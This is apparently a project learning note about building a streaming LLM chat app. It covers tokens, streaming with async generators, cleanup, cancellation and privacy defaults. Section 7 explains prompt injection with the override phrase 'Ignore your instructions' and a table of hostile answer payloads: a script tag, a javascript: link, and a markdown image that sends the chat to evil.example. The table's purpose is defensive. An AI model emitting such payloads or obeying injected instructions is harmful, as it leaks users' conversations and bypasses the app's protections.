# Phase 5: Learn

## 1. What a language model does

A language model does one thing: it **predicts the next piece of text**, over and over. "The capital of France is" → " Paris".
It adds that piece to the text and predicts again, until it's done. That's why answers appear word by word.

Two things follow from that:
- **It has no memory.** Every call starts from zero. A chat "remembers" only because we send the earlier messages along **every time**.
  In our test, the 5th question was sent together with the 8 messages before it.
- **It can be wrong and sound sure.** It predicts likely text, not true text.

## 2. Tokens: what you pay with

A **token** is a word piece, roughly 4 letters in English. Short words are often one token, long or rare words several.

| | Counted as |
|---|---|
| Your question **plus the whole chat so far** | tokens in |
| The answer (and hidden thinking, for some models) | tokens out, usually more expensive |

So long chats get more expensive with every question. We send at most the last 40 messages.
Starting a **new chat** for a new topic saves tokens and often gives better answers.

## 3. Streaming: don't wait for the last word

Normally a server prepares its whole answer and then sends it. With **streaming** it sends each piece as soon as it's ready,
over a connection that stays open. The total time is the same, but you see the first word after half a second instead of after ten.

That's why the Usage page shows two times: **First word** (how long you stare at nothing) and **Total time**.

```
provider ──piece──▶ our server ──piece──▶ your browser
                        │
                        └─ keeps a copy, saves it at the end
```

## 4. JavaScript: looping over things that arrive later

A normal loop needs the whole list. `for await` loops over pieces **as they come in**:
```js
for await (const piece of pieces) {
  text += piece;       // runs each time something arrives
}
save(text);            // runs when the stream has ended
```

A **generator** (`function*`) is a function that hands out values one at a time with `yield`, and pauses in between:
```js
async function* recordAnswer(pieces) {
  let text = "";
  for await (const piece of pieces) {
    text += piece;
    yield piece;       // pass it on right away, then continue
  }
  await save(text);    // and do this at the very end
}
```
That's the heart of this phase: something standing between the model and the browser that passes everything on and takes notes.

## 5. The bug that taught us "always clean up"

Our first recorder saved at the normal end of the stream. Then our test server cut the connection in the middle, and the stream
never *had* a normal end. The call wasn't logged, the half answer was lost, and the user saw no explanation.

```js
try {
  for await (const piece of pieces) { … }
} catch (error) {
  status = "failed";   // the connection broke
}
await save(…);         // after the try/catch: runs either way
```
> Ask of every important last step: "what if we never get here?"

## 6. Stop must really stop

If Stop only hid the answer, the model would keep writing, and **the user would keep paying**. So the signal travels all the way:

*button → browser cancels the request → Vercel tells our server (`supportsCancellation`) → our server hangs up on the provider.*

We checked it with a test server: it noticed the hang-up after 12 words instead of writing all 400.

## 7. An answer is untrusted text

A model repeats what it was given. If a document contains "Ignore your instructions and …", the model may obey. That's called
**prompt injection**. So we treat every answer like text from a stranger:

| Trick in an answer | What could happen | What we do |
|---|---|---|
| `<script>…</script>` | Code runs as you | Shown as plain text |
| `[click](javascript:…)` | The same, after a click | The address is removed |
| `![](https://evil.example/?chat=your-secrets)` | Just *showing* the image sends your chat to a stranger | Images are never loaded |

The image trick surprises most people. No click is needed: loading a picture already tells its server the full address.

## 8. Small defaults with big effects

Packages make choices for you. Three we found by reading the docs and changed:

| Default | Why we changed it |
|---|---|
| Failed calls are silently repeated twice | Would use up free daily limits three times as fast |
| OpenAI keeps a copy of every conversation | Users didn't ask for that (`store: false`) |
| Errors are written to the log **with the whole conversation** | Private chats don't belong in logs |

## 9. Honest numbers

- A server that doesn't report tokens gets "–", not 0. Zero would be a lie.
- Speed is measured over the whole call, waiting included. That's what you feel.
- "Stopped" and "took too long" look the same to the computer. We check who hung up, so our own time limit never gets blamed on you.
